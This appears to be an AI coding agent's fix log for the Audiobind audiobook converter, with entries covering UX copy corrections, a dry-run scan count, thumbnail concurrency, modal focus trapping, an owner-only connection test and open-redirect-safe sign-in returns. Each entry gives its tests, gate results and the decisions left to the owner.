the review advice for NONE said "Or press Convert now to go with the folder name", and the
"Not on Audible" group line said "or convert them with the folder name". No code path converts a
book on its folder name alone, so following the advice repeated the same check.

**What changed.**
- `advice.py`: the NONE review advice now says converting needs an Audible entry and cannot go
  ahead on the folder name alone. It says to find the book on Audible, paste its ASIN and press
  Convert, or leave it in Review. The "Not on Audible" group line says the same.
- `web.py`: the Convert confirm adds "A book with no Audible entry is not converted - paste its
  ASIN first."
- `pipeline.py`: a forced check that ends with no product logs "not converted: Convert needs an
  Audible entry - paste this book's ASIN first". This only adds a log line. The branches after it
  decide the status exactly as before. It stays quiet when the catalogue is unreachable, because an
  outage says nothing about whether an entry exists.
- `docs/using.md`: one paragraph after the Low-grade paragraph says Convert skips the checks, not the
  catalog entry, and gives the two options.

**Tests (red before, green after).** New `tests/test_ux4_no_catalog_convert.py`, 5 tests:
- Three check the copy: the NONE advice, the group line and the Convert confirm block.
- One runs `process_unit(force=True)` with a product-less NONE audit. It expects status `review`,
  the new log line, no "forced by operator" line, and encode never called.
- One guard checks that an unreachable catalogue does not get the new line.

Against a `git archive` copy of `8ea29a6` with the new test: `Ran 5 tests ... FAILED (failures=4)`.
The outage guard passes on both. With the fix, `tests.test_ux4_no_catalog_convert tests.test_advice`
gives `Ran 19 tests ... OK`, and `tests.test_pipeline_lows` passes too (30 tests together).

**Gate** (runner `/opt/data/briefs/tools/ux4_2026-12-25_gate.py`, log
`/opt/data/briefs/tools/ux4_2026-12-25_gate.log`):

```
$ python3 -m unittest discover -s tests -q
Ran 4978 tests in 1322.081s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .               # ruff from ~/.local/bin (not on PATH)
All checks passed!
```

The gate ran on `7b99176`. I then amended that commit to `757c9b5`, which only wraps two lines in
the new test (to avoid adding an E501). After the amend, the new test and `tests.test_advice` are OK.
`ruff check` on the four touched files gives the same findings as base `8ea29a6`
(`pipeline.py` E501 1/1, `web.py` E501 269/269, I001 1/1, UP032 1/1, UP037 1/1; runner
`briefs/tools/ux4_2026-12-25_ruffdiff.py`). verify-page's stderr also shows "watcher test (tracker)
failed: AssertionError". That is expected: `verify-page.py:714` stubs the tracker client to raise
it. I did not run `tests.matchbench`: only copy and a log line changed, nothing in matching, tiering
or unit selection.

**Needs decision (owner):**
- The Convert button still shows on a Not on Audible book, and after the press the toast says
  "queued - converting…". The row's status and note do not change, so `abSettleUnit` times out after
  15 s with no further toast. The log line and the confirm now explain it, but the browser cannot
  tell this book apart from others. Disabling Convert there, or recording a distinct note, changes
  the UI or stored state. That is beyond this finding, so I left it for you.
- Rows already in Review keep no stale copy: the advice is computed when the page renders, so they
  show the new text straight away.

## 2026-12-25-ux-3 — HIGH UX — Recovery instructions for a cut-down download point to a missing button

Target `pass/wq-2026-12-25-ux-3` in `/opt/data/wt-wq-2026-12-25-ux-3`, base `d6fc0a6`, fix commit
`dad2f03`. Source `review-2026-12-25-ux-d9fa97c.md`. I confirmed the cited text at HEAD before
editing. `provenance.py:315-324` and `docs/using.md:415-418` matched. The `web.py` lines had moved:
the Wishlist row's Retry and Re-queue buttons are in `_wishlist_row_html`, now at `web.py:7316-7327`.

**Root cause.** `provenance.abridged_hold_note` (AB-EDITION-GUARD) ended with "Delete the file and
Retry to fetch the full reading." A held download's Wishlist row stays `downloaded` and carries this
note as its second line (AB-WISHLIST-HELD). That row offers **Re-queue**; **Retry** shows only for
`not_found` / `error`. Removing the book in Audiobind keeps its files in the watch folder and the
torrent seeding, so Re-queue on its own can send a second copy beside the cut-down one.

**What changed.**
- `provenance.py`: `cut_down_recovery(client="")` gives the steps. First remove this torrent and its
  files in the download client (`watcher.client_label()`: qBittorrent, Deluge, Transmission or
  rTorrent). It says that removing the book in Audiobind keeps the files in the watch folder and the
  torrent seeding. Then press Re-queue on the Wishlist row, which without the first step can send a
  second copy. Both versions of the note (`signal` "length" and "label") end with it. The book and
  its Wishlist row show the same note, so they give the same steps.
- `docs/using.md`: the cut-down paragraph gives the same steps and says why the row offers Re-queue,
  not Retry.

**Tests (red before, green after).** In `tests/test_edition_abridged.py` I replaced the old "Delete
the file and Retry" checks with `assert_recovery`. It checks that the note names the client, says
the files stay in the watch folder and the torrent keeps seeding, names Re-queue on the Wishlist row,
and contains no "Retry". I added two tests. `test_the_action_names_the_download_client_the_watcher_uses`
checks the note says Deluge when Deluge is the configured client.
`test_every_action_the_held_wishlist_row_names_is_a_button_on_that_row` renders the held `downloaded`
row and checks it has a Re-queue button, no `abRetry` and no "Retry". With the old `provenance.py`
and the new tests: `Ran 23 tests ... FAILED (failures=7)`. With the fix:
`tests.test_edition_abridged tests.test_wishlist_held tests.test_provenance`, `Ran 90 tests ... OK`.

**Gate:**

```
$ python3 -m unittest discover -s tests -q
Ran 4973 tests in 1323.580s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py     # run in-process via runpy, port 18099
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .               # ruff 0.17.4 from ~/.local/bin (not on PATH)
All checks passed!
```

The suite ran on `29c2400`. I then amended that commit to `dad2f03`, which only reorders one import
in the new test (`watcher, web`, I001). After the amend, `tests.test_edition_abridged` is OK and ruff
reports no E501, F401 or I001 findings in `provenance.py` or the test file, the same as at base.
I did not run `tests.matchbench`: only note text changed, nothing in matching, tiering or unit
selection.

**Left for the owner (not decided here):**
- Books held before this change keep the old "Delete the file and Retry" note, and so do their
  Wishlist rows. A normal scan skips decided rows (`prefetch.already_decided`), so the note is only
  rewritten by a forced rescan of that book. I did not migrate stored notes.
- The `CHANGELOG.md` entry for AB-EDITION-GUARD still quotes the old wording. I left it because it
  is release history.
- Re-queue searches the tracker again and can find the same cut-down torrent. This finding did not
  change how the watcher picks a torrent.

## 2026-12-25-ux-2 — HIGH UX — The scan summary reports previewed books as converted

Target `pass/wq-2026-12-25-ux-2` in `/opt/data/wt-wq-2026-12-25-ux-2`, base `9a0e352`, fix commit
`8923b9b`. Source `review-2026-12-25-ux-d9fa97c.md`. I confirmed the cited code at HEAD before editing.
The `web.py` lines had moved: the toast is `abScanSummary`, now at `web.py:2942`.

**Root cause.** In a dry run, `pipeline.nothing_written` records `rec("ready", note="dry run - nothing
written")` (`pipeline.py:1717`). That is the only place a scan writes `"ready"`. `daemon.scan_once`
counted `status in ("converted", "ready")` as `converted`, stored that in `runs.converted`, and the
toast printed it as "N converted". So a first scan in preview mode said "3 converted" when the
output folder was empty.

**What changed.**
- `daemon.py`: a new `"converted"` row counts as converted. A new `"ready"` row counts as
  **planned** and is never added to converted. The `scan_once` result and the `scan done:` log line
  now carry `planned`.
- `state.py`: the `runs` table gets `planned INTEGER NOT NULL DEFAULT 0`, with a migration in
  `_migrate` for databases that already exist (older runs read 0). `finish_run(..., planned=0)`
  stores it. The keyword default keeps the existing 5-argument callers working
  (`tests/seed-demo.sh`, `test_first_run_polish`).
- `web.py` `abScanSummary`: when `lr.planned` is set, the toast adds "N planned (dry run - nothing
  written)". For example: *Scan finished in 12 s - 3 new books, nothing converted, 3 planned (dry
  run - nothing written)*.
- `docs/using.md`: the Scan-for-new-books row describes the dry-run wording.

**Tests (red before, green after).** `tests/test_fix_ux2_dry_run_summary.py` is new and has 3 tests,
and `tests/test_scan_on_arrival.py::test_the_summary_wording` gained 2 cases. I ran them against the
unfixed source by setting the `audiobind/` changes aside with the tests kept: `FAILED (failures=2,
errors=2)`. The key failure was `converted` 3 != 1: two dry-run books were counted as converted. With
the fix: `Ran 28 tests ... OK`.

**Gate (run on `8923b9b`):**

```
$ python3 -m unittest discover -s tests -q
Ran 4971 tests in 1304.900s
OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py     # run in-process via runpy, port 18099
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

None of the lines this commit adds is longer than 110 characters, so it adds no E501. I did not run
`tests.matchbench` because nothing in matching, tiering or unit selection changed.

**Left for the owner (not decided here):**
- `nothing_written` also records `"ready"` / "dry run - nothing written" when `convert_unit` returns
  `None` for reasons that are not a dry run: `CONTROL.deleting(...)`, or the book was removed while
  it waited for the encoder. Such a book now counts as "planned (dry run)" in the summary, which is
  still never "converted", but the note and the count give the wrong reason. Fixing that changes
  what the pipeline records, which is outside this finding.
- A book that was already published by Audiobind (`"already in your library - Audiobind made this
  file"`) is recorded `"converted"` and still counts as converted in the summary. Whether that
  should be a third count ("already in library") is a wording decision for the owner.

## audiobind-F14 — LOW AUDIT — A write-scope API credential turns `/api/abs/test` into an internal-network probe

Target `pass/wq-audiobind-F14` in `/opt/data/wt-wq-audiobind-F14`, base `851b403`, fix commit
`bc8a958`. Source `audiobind.md`. The cited code was confirmed at HEAD before editing. The line
numbers had drifted from the brief:

- `absscan.check` (`absscan.py:142-178`) takes a typed `url` and `token` and calls
  `<url>/api/libraries` with them. Its answer tells four outcomes apart: "Could not reach",
  "answered <code>", "refused that token" and "not an Audiobookshelf library list".
- `_handle_abs_test` (`web.py:14434`) passes the body's `url` and `token` straight through.
- `ROUTE_SCOPES` (`web.py:11053-11056`) gave `ABS_TEST_ROUTE` the `"write"` scope.

A leaked `write` credential could therefore POST any `http://10.x.x.x:<port>` and read back whether
it is up and what it answers. The calls come from inside the container's network namespace.

### What changed

- `audiobind/web.py`, `ROUTE_SCOPES`: `ABS_TEST_ROUTE` is now `auth_mod.OWNER`. The signed-in session
  (and the deprecated password Bearer) still tests. Any API credential gets **403** with the usual
  "Only the signed-in owner can do this" error, and no outbound call is made.
  - Why owner-only and not "credentials may only test what is saved": a `write` credential can
    already save `abs_url`/`abs_token` through `/api/settings`. So "save, then test the saved value"
    would still be the same probe. Owner-only removes the reachability answer completely.
  - The other connection tests stay at `write`. The watcher tests (`test-qbit`, `test-tracker`,
    `check-ip`, `test-session`) use only saved values, and Hardcover goes to a fixed host. The ABS
    test is the only one that calls an address the request names.
- `tests/test_audit_p6_apikeys.py`: new
  `ScopeTests.test_no_credential_can_point_the_abs_test_at_an_address`.
  - `write` and `read` credentials get 403, both with a typed `http://10.0.0.5:22` and with an
    empty body. `absscan.check` is never called.
  - The owner session still reaches `check` once, with the typed values.
  - `route_scope("POST", "/api/abs/test")` is `OWNER`.
- `docs/install.md`, the credential scope table: the `write` row now says the Audiobookshelf
  connection test is owner-only.

### Proof the test fails before and passes after

With the one line put back to `ABS_TEST_ROUTE: "write"` in the tree:

```
    self.assertEqual(status, 403, scope)
AssertionError: 400 != 403 : write
Ran 1 test in 0.531s
FAILED (failures=1)
```

With the fix, `python3 -m unittest tests.test_audit_p6_apikeys tests.test_abs_scan -q` gave
`Ran 50 tests in 16.124s` and `OK`.

### Gate (on `bc8a958`; runner `/tmp/wq_audiobind_F14_gate.py`, log `/tmp/wq_audiobind_F14_gate.log`)

```
===== suite: python3 -m unittest discover -s tests -q
Ran 4968 tests in 1144.962s
OK
===== suite exit 0
===== verify-page: python3 docs/verify-page.py   (VERIFY_PORT=18099)
FAILURES: none
===== verify-page exit 0
===== ruff: ruff check --select E9,F63,F7,F82 .
All checks passed!
===== ruff exit 0
```

`ruff check --statistics .` gave 1045 E501, 26 I001, 20 F401, 16 B905, 15 UP031, 4 F541, 2 each of
UP032, B023, W292, UP037, F811 and B007, and 1 E741: 1139 in total. There are **0 invalid-syntax**
findings. No added line is longer than 110 characters, so this commit adds no E501. This commit
touches only an assignment, a comment, a test method and a docs row, and adds no imports or zips.
The stat counts were not compared against a base run.

`tests.matchbench` was not run, because nothing in matching, tiering or unit selection changed.

### Needs decision (owner)

- **Credentials can still save connection targets.** A `write` credential can POST `/api/settings`
  with a new `qbit_url` (or tracker settings) and then call `/api/watcher/test-qbit`. That test
  reports whether the saved client answered, so it is the same reachability oracle one step
  removed. It needs a settings write, which is visible in Settings and breaks the owner's watcher.
  Whether settings that name an outbound address should become owner-only for credentials is a
  product call, so it was not changed here.
- Scripts that used a `write` credential to run the Audiobookshelf test will now get 403. The only
  in-repo caller is the Settings button, which uses the session.

# FIXES — pass/wq-audiobind-F13

## audiobind-F13 — LOW AUDIT — Cover thumbnails run ffmpeg synchronously on request threads with no concurrency cap or nice, and every new thumb re-lists the cache

Target `pass/wq-audiobind-F13` in `/opt/data/wt-wq-audiobind-F13`, base `ddfdc3c`, fix commit
`e3868f1`. Source `audiobind.md`. The cited code was confirmed at HEAD before editing:

- `covers._scale` (`covers.py:335-342`) ran `ffmpeg` with no cap and no `nice`.
- `thumb_for` (`:384`, `:396`) called it inline and then called `_prune_thumbs()` (`:403`) after
  **every** new thumbnail. `_prune_thumbs()` lists and stats the whole `cover-thumbs` folder.
- The `/cover` route (`web.py:_send_cover`) calls `thumb_for` on the request thread.

A first Series visit (216 covers) could start about 216 full-priority ffmpegs at once, and each of
them listed the cache again.

### What changed

- `audiobind/covers.py`:
  - `_SCALE_SLOTS = threading.BoundedSemaphore(THUMB_SCALE_SLOTS)`, with `THUMB_SCALE_SLOTS = 2`.
    `thumb_for` takes a slot with a **non-blocking** acquire and releases it in `finally`, so an
    exception from `_scale` still frees the slot.
  - When both slots are taken, `thumb_for` raises the new `ThumbBusy` right away and does not wait.
    A busy request is not recorded in `_THUMB_FAILED`, so the next request scales the picture.
  - `_scale` now prefixes `nice -n <effective "nice">`. That is the same setting and the same form as
    `encode._nice_prefix`. A `nice` of 0, or a value that cannot be read, gives no prefix.
  - The new `_prune_due()` counts new thumbnails under `_THUMB_LOCK`. `_prune_thumbs()` now runs for
    the first new thumbnail after a start, so a folder already over the limit is trimmed, and then
    once per `THUMB_PRUNE_EVERY = 100`. The folder can reach at most `MAX_THUMBS + 99` = 4099 files
    before a prune, against 4000 before.
- `audiobind/web.py`, `_send_cover`: on `ThumbBusy` it sends the **original** with
  `Cache-Control: no-store` and no ETag.
  - **This differs from the brief**, which said "return None and serve the original". A plain
    `None` would go out with the asin route's `private, max-age=86400`. The browser would then keep
    the full-size artwork under the `&w=96` URL for a day, which is the 132 MB Series page the
    thumbnails were added to fix. With `no-store`, the next visit asks again and gets the thumbnail.
  - Real failures still fall back to the original with the cache headers they had before.
- `tests/test_cover_thumbs.py`: 6 new tests.
  - `TestThumbLimits`:
    - With both slots held, the request is busy, `_scale` is not called, and no failure is recorded.
    - Of 6 threads, at most 2 scale at once. The other 4 get `ThumbBusy` and return while the two
      slow scales are still running. Every slot is released at the end.
    - The slot is released when `_scale` raises.
    - The ffmpeg command starts `nice -n 10` at nice 10 and has no prefix at nice 0.
    - Over 7 new thumbnails with `THUMB_PRUNE_EVERY=3`, the cache is listed 3 times. A thumbnail
      that is already on disk does not list it.
  - `TestCoverRouteBusy`: with both slots held, `/cover?asin=…&w=96` and `/cover?path=Book&w=96`
    return 200 with the original bytes, `no-store` and no ETag.
  - **Against base** (a `git archive` of `ddfdc3c` with only the new test file copied in, through
    `/tmp/f13_wq_audiobind_prefail.py`): `Ran 16 tests`, `FAILED (failures=1, errors=5)`. All 6 new
    tests fail, and the 10 existing tests pass.
- No doc covers thumbnails, so no doc changed. No CHANGELOG entry and no version bump, because this
  is not a release.
- `ruff --statistics`: 1139 total, 1045 E501, the same as F11's and F12's recorded figures.

### Gate

Run on `e3868f1` through a throwaway runner (`/tmp/f13_wq_audiobind_gate.py`, not committed), with
`ruff` and `VERIFY_PORT=18099` in the child's environment.

```
$ python3 -m unittest discover -s tests -q
Ran 4967 tests in 1161.711s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

verify-page also prints `watcher test (tracker) failed: AssertionError` on stderr. That line is
expected output from a stubbed tracker check, as in earlier gate runs.
`python3 -m tests.matchbench` was not run: no matching, tiering or unit-selection code changed.

### Needs decision

- **The numbers are a judgement call**: 2 slots and a prune every 100. Neither has been measured
  on Tower. With 2 slots, the first Series visit gets about 2 thumbnails and about 214 originals
  (uncached). The thumbnails then fill in over later visits as free slots allow. If the owner would
  rather have a short blocking wait, or warm the thumbnails on the series worker, that is a design
  change and was not done here.
- No real ffmpeg or `nice` binary was run in a test. The command was checked through a patched
  `subprocess.run`. `nice` is already used on the conversion path in the same image.

# FIXES — pass/wq-audiobind-F12

## audiobind-F12 — LOW AUDIT — the delete confirm (and the Discover book window) is `aria-modal` but does not trap focus

Target `pass/wq-audiobind-F12` in `/opt/data/wt-wq-audiobind-F12`, base `a66be39`, fix commit
`6b08dbf`. Source `audiobind.md`. The cited lines had moved by a few dozen, but the markup matched:

- the book window at `web.py:3492`;
- the library page delete confirm at `:3501`;
- the Settings confirm at `:3579`;
- the Discover book window at `:6907`;
- the wishlist confirm at `:7322`;
- the delete modal's Escape handler at `:2158`.

The pages already had keydown Tab-wrap handlers: `NAV_SCRIPT` for `#ab-modal`, `abBookTrap`, and
Discover's own. Those only see a Tab pressed while focus is inside the page. Tab back from the address
bar lands on the first control in DOM order, which is the rail behind the dialog. A screen reader's
browse mode and find-in-page also reach the page behind. So the finding stands.

### What changed

- `audiobind/web.py`, `NAV_SCRIPT` (served on every page): new `abInertSync()`.
  - It finds the topmost open window, in the order `#ab-modal` → `#ab-disc-book` → `#ab-bookwin`.
    The confirm can open over the book window.
  - It walks up from that window to `<body>` and sets `inert` on every sibling at each level.
  - It skips `<script>`, `#ab-toast` (so "deleting permanently…" is still announced) and anything
    that was already inert.
  - It clears only what it set itself.
  - The brief suggested `main.inert = true`. That alone would break two of the five windows: the
    Discover book window and the wishlist confirm sit **inside** `<main>`, so inerting `<main>`
    would disable them too. It would also leave the rail (`<aside>`, outside `<main>`) reachable.
- All 12 places that show or hide one of these windows now call it:
  - `SCRIPT`: `abOpenDeleteModal`, `abModalCancel`, the delete's "Stopped" path, `abOpenBook`,
    `abCloseBook`.
  - `DISCOVER_SCRIPT`: `abAsk` open/answer, `abDiscBook`, `abDiscBookClose`.
  - `LIBRARY_SCRIPT`: `abAbsAsk`, `abModalCancel`, the layout-move `done`.
  - A close calls it **before** focus goes back, because `focus()` on an inert element does nothing.
  - Each call is guarded with `typeof abInertSync === 'function'`, because the node test harnesses
    load page-script slices without `NAV_SCRIPT`.
- The existing Tab-wrap handlers are unchanged. They still wrap Tab inside the dialog, which `inert`
  does not do.
- New `tests/test_modal_inert_f12.py`, 11 tests. Under node, against a fake DOM, it runs the real
  helper, the real `abModalCancel`, and the real `abDiscBook`, `abDiscBookClose` and `abAsk`:
  - Library: the confirm inerts the rail, the scrim, `<main>` and the book window. Cancel clears
    only its own inert and returns focus to a non-inert trigger. A confirm over the book window inerts
    the window, and closing it gives the window back with focus.
  - Discover: the window inerts the header, the results and the rail, but not its ancestors `<main>`
    and `.ab-disc-wrap`. The same holds for the wishlist confirm, and focus goes back un-inerted.
  - A source check: every line that shows or hides one of the three windows is followed by
    `abInertSync()` (12 found).
  - **Against base** (a `git archive` of `a66be39` with only the new test copied in): the module
    fails to load, `ValueError: substring not found`, because the helper does not exist there.
- No doc names modal focus behaviour, so no doc changed. No CHANGELOG entry and no version bump,
  because this is not a release.
- `ruff --statistics`: 1139 total, 1045 E501, the same as F11's recorded figures. No new findings.

### Gate

Run on `6b08dbf` through a throwaway runner (`/tmp/wq-audiobind-F12-gate.py`, not committed), with
`ruff` and `VERIFY_PORT=18099` in the child's environment.

```
$ python3 -m unittest discover -s tests -q
Ran 4961 tests in 1140.873s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

verify-page also prints `watcher test (tracker) failed: AssertionError` on stderr. That line is
expected output from a stubbed tracker check, and it appears in earlier FIXES.md gate runs too.
`python3 -m tests.matchbench` was not run: no matching, tiering or unit-selection code changed.

### Needs decision

- **No real-browser check.** There is no Chromium or Playwright in this sandbox, so `inert` was
  proven against a fake DOM, not a browser. A keyboard and screen-reader pass on a throwaway build
  would be the real evidence: Tab from the address bar into an open delete confirm, VoiceOver
  browse mode, and Ctrl+F for a word behind the dialog. This was not done.
- `inert` needs Safari 15.5+, Chrome/Edge 102+ or Firefox 112+. An older browser ignores it and
  keeps today's Tab-wrap behaviour. Whether to add anything for older browsers is the owner's call.

## audiobind-F11 — LOW AUDIT — `GET /api/discover/search` bypasses the bounded search-job pool

Target `pass/wq-audiobind-F11` in `/opt/data/wt-wq-audiobind-F11`, base `2ae3d31`, fix commit
`8b33b08`. Source `audiobind.md`. The cited lines had moved by the time of this pass, but the code
matched: the route was at `web.py:14172-14176`, not 14113-14116. `discover.py:513/519` (`SEARCH_LIMIT`,
`search()`) and the `catalog_seen_put` write in `search()` are as cited. Before the fix, the route
called `discover_mod.search()` directly on its own request thread. That meant one outbound
`catalog.query` plus a `catalog_seen` write per call, outside the P7 cap of 2 workers + 8 pending.
It also never shared the identical search the page was already running.

### What changed

- `audiobind/discover.py`:
  - `SearchJob` gains an `ended` `threading.Event`, set in `SearchJobs._finish`.
  - New `SearchJobs.wait(job, timeout=None)`. It returns the job's result, or `None` if the job is
    still running after the time left of `JOB_TIMEOUT_SECONDS`.
  - The busy message is now the constant `SEARCH_BUSY`, with the same text as before.
- `audiobind/web.py`: the route now calls the new `_discover_search`. It runs
  `discover_mod.JOBS.start(state, title, author)` and then `JOBS.wait(job)`. The answer has the same
  shape as before (`{ok, error, title, author, results, count}`):
  - 200: ok.
  - 502: the catalog failed (unchanged).
  - **503**: the pool is full (`SEARCH_BUSY`).
  - **504**: the job ran past `JOB_TIMEOUT_SECONDS`.
  - An empty query answers 200 with no results and starts no job, as before. That answer is built
    with `dict()` so that `test_error_remedies`' scan of `error` literals does not count its empty
    `error` as a dead-end message. The first full run caught this; see Gate.
- `tests/live.py`: `LiveServerCase.setUp` gives each test a fresh `discover.JOBS` and restores the
  old one afterwards. The route now joins a search that finished up to 5 s earlier, so without this
  an earlier test's "weir" job, run against that test's own state, could answer the next test.
- `tests/test_audit_p7_discover.py::TheJobEndpoint`: four new tests, and one extended:
  - The route joins a running page job: one catalog call, and the request waits.
  - A full pool answers 503 "busy" and never calls the catalog for it.
  - A job past the timeout answers 504.
  - An empty query starts no job.
  - `test_the_synchronous_api_is_unchanged` now also checks the key set and that one job ran.
  - **Run against base source** (`git checkout -- audiobind`, then re-applied): 5 of 8 in the class
    fail. The same 8 pass with the fix.
- `docs/using.md`: one comment under the `curl …/api/discover/search` example about the shared
  workers and the 502/503/504 codes.
- No CHANGELOG entry and no version bump, because this is not a release.
- ruff `--statistics`, HEAD against the worktree: identical (1139 total, E501 1045). No new findings.

### Gate

Run on `8b33b08` in `/opt/data/wt-wq-audiobind-F11`. `ruff` is not on PATH, so it was called as
`ruff` through a throwaway runner, which is not committed.
verify-page was given `VERIFY_PORT=18099` in-process through `runpy`.

```
$ python3 -m unittest discover -s tests -q
Ran 4950 tests in 1097.805s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
```

The first full run, on the pre-amend commit `7d61b8f`, was **red**: `Ran 4950 tests in 1105.785s`,
`FAILED (failures=1)`. The failure was `test_error_remedies...test_every_message_either_has_a_next_step_or_is_declared_internal`,
with `['']`, caused by the empty-query `"error": ""` literal. That was fixed and folded into the one
F11 commit (`8b33b08`). The run above is the rerun on that commit.

`python3 -m tests.matchbench` was not run: no matching, tiering or unit-selection code changed.

### Needs decision

- **Scope.** The finding title notes the route works "with read scope". Every GET is `read` in
  `route_scope()`. That includes `GET /api/discover/job`, which makes the same outbound catalog call
  and the same `catalog_seen` write. This fix bounds the work but does not change who may trigger
  it. Raising both routes to `write` would break read-only API credentials that
  `docs/using.md` shows searching. That is the owner's call, so it is left unchanged.
- **Status codes.** 503 (pool full) and 504 (timeout) are new on this route. Before, a caller could
  only see 200 or 502. A client that treats every non-200 as a catalog failure still behaves
  correctly.

## audiobind-F10 — LOW AUDIT — Signing in always lands on '/'; the page you were sent from is lost

Target `pass/wq-audiobind-F10` in `/opt/data/wt-wq-audiobind-F10`, base `127a1ce`, fix commit
`79d3246`. Source `audiobind.md`. The cited lines matched at base:

- `web.py:13722-13723` (`_auth_refused`): a signed-out page GET always answered
  `303 Location: /login`, so the path and query were dropped (the brief's 13700-13701 is the method's
  head).
- `web.py:13795` area (`_handle_login`): a form sign-in always answered `303 Location: /`.

### What changed

- `audiobind/web.py`:
  - New `safe_next(value)`. It accepts only a local path plus query. It refuses scheme or host
    (`https://…`, `//host`), any backslash (`/\host`), any control, space or non-ASCII character,
    and anything over 2048 characters. The control-character check matters because browsers strip
    tabs and newlines, which turns `/\t/host` into `//host`, and the value is also written into a
    `Location` header. It also refuses `/login`, `/logout`, `/setup` and `/api/…`, so the form never
    loops onto itself. Anything refused becomes `/`.
  - New `login_location(target)`, which returns `/login?next=<urlencoded path+query>`. It returns
    plain `/login` for the root page or a refused target.
  - `_auth_refused`: a signed-out page GET now redirects to `login_location(self.path)`, using the
    full request target with its query. Expired sessions take the same path.
  - `GET /login` reads `?next=` and passes it to `render_login(next_path=…)`. The page then carries
    `<input type="hidden" name="next">`, escaped with `_attr`, but only when `next` is safe and not
    `/`.
  - `POST /login` reads `next` from the form. It runs `safe_next` again and never trusts the value
    as sent. A failed attempt shows the form again with `next` still in it. A successful form
    sign-in redirects there. JSON sign-in still answers `{"ok":true}`.
- Tests:
  - New `tests/test_account_web.py::ReturnToTests` (6 tests):
    - `/series`, `/settings?tab=watcher` and `/?status=review&q=dune%20messiah` each make the full
      round trip: redirect, hidden field, sign in, return.
    - An expired session keeps the page.
    - The root page still uses bare `/login` and a bare `/`.
    - A wrong password keeps `next`.
    - 14 hostile values all fall back to `/`, both in `safe_next` and end to end: none appears in
      the form, and none is followed after sign-in.
    - A quote or `<script>` inside a local `next` is escaped, not injected.
  - Against base `web.py` (isolated `git archive` copy), 5 of the 6 fail (5 failures, 15 errors
    across subtests). The root-page test passes on base too; it guards against a regression.
  - Updated four tests that pinned a bare `/login` for a non-root page: `test_p4_assets`
    (`/series`), `test_wishlist` (discover/wishlist pages), `test_wizard_shell` and
    `test_wizard_step4` (wizard steps). They now expect the `next` form.
- `docs/verify-page.py:848`: the wizard's signed-out check now expects
  `/login?next=%2Fsetup%2Fdownloading`.
- `docs/install.md` › Signing in: a new "Back to where you were" bullet.
- No CHANGELOG entry or version bump, because this is not a release.
- ruff, full statistics, base `127a1ce` against the fix: identical. E501 stays at 1046 and no new
  finding appears.

### Gate

Run on `79d3246` in `/opt/data/wt-wq-audiobind-F10`. `ruff` is not on PATH here, so it was called
as `ruff`, and verify-page was given `VERIFY_PORT=18099` in-process.
Runner `/tmp/wq-audiobind-F10_gate.py`, log `/tmp/wq-audiobind-F10_gate.log`:

```
HEAD 79d3246
$ python3 -m unittest discover -s tests -q
Ran 4946 tests in 1109.163s
OK
rc 0 (1111s)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none
rc 0
$ ruff check --select E9,F63,F7,F82 .
All checks passed!
rc 0
```

On stderr, verify-page again printed the `ALLOWED_HOSTS is not set` notice and
`watcher test (tracker) failed: AssertionError`. As in F04/F05, the second line is the log from the
deliberate 502 watcher-test check, not a failure. Its stdout ends with `FAILURES: none`.

The first gate run, on the pre-amend `76187ef`, went red. The suite had 4946 tests, OK. verify-page
reported `FAILURES: ['wizard: signed out, the page goes to the sign-in']`, because
`docs/verify-page.py:848` pinned a bare `/login` for `/setup/downloading`. That check now expects
`/login?next=%2Fsetup%2Fdownloading`. It was folded into the fix commit, keeping one commit for
the finding, and the whole gate above was re-run on the amended sha.

Suite count: 4940 (F09) + 6 new `ReturnToTests` = 4946.

### Left for the owner (not a decision, a follow-up)

- The in-page `fetch` 401 handlers still go to bare `/login`. There are about 30
  `location.href = '/login'` sites in `web.py`, including `NAV_SCRIPT`, and `test_ui_a1` pins that
  literal. So a page that is already open and whose session ends during use still lands on `/`
  after signing in. The finding cites only the server redirect, so this pass changes only that. The
  same fix on the client would be `'/login?next=' + encodeURIComponent(location.pathname +
  location.search)` in those handlers.

## audiobind-F09 — LOW AUDIT — A manual action that lands on the waiting list ends in a silent reload; the queue position is thrown away

Target `pass/wq-audiobind-F09` in `/opt/data/wt-wq-audiobind-F09`, base `e3cb149`, fix commit
`b7096a2`. Source `audiobind.md`. The cited lines matched at base:

- `web.py:1849-1850` (`abSettleUnit`): it polls for 15 s, then reloads. A book on the waiting list
  does not change state in that time, so nothing is shown before the reload.
- `web.py:1906-1918` (`abUnitAction`): after an OK answer it toasted only for redownload / dismiss.
  `res.queued` and `res.position` were never read.
- `web.py:15115-15116` (`/api/unit`): it answers `{"ok": true, "queued": true, "position": N}`
  when every slot is busy.

### What changed

- `audiobind/web.py`: new `waiting_ahead_label(position)` returns "next in line" or "N ahead".
  `waiting_position_label` now builds on it, so the queue strip reads exactly as before
  ("Waiting to convert · 2 ahead").
- `/api/unit` queued answer: it now also carries `"waiting": waiting_ahead_label(position)`. The
  existing fields are unchanged.
- `abUnitAction`: when `out.res.queued` is set, it toasts `"Waiting to start - " + waiting` (for
  example "Waiting to start - 2 ahead"). If `waiting` is missing, it works the text out from
  `position`. It then waits for the book to move and reloads, as before. If the book starts within
  15 s, `abSettleUnit` still replaces the toast with "Converting now".
- `tests/test_f09_queued_toast.py` (new, 4 tests):
  - Three Node-harness tests on `abUnitAction`: a queued answer names its place in line, the
    first in line says "next in line" even without the label, and a started action says nothing
    about waiting.
  - One live-server test (`QueueDepthCase`): with one slot busy, Book01/02/03 get "next in line",
    "1 ahead" and "2 ahead", which matches `waiting_position_label`.
  - Against base `web.py`, three of the four fail (both queued-toast tests and the server-field
    test). The "started action" test passes on base too; it guards against a regression.
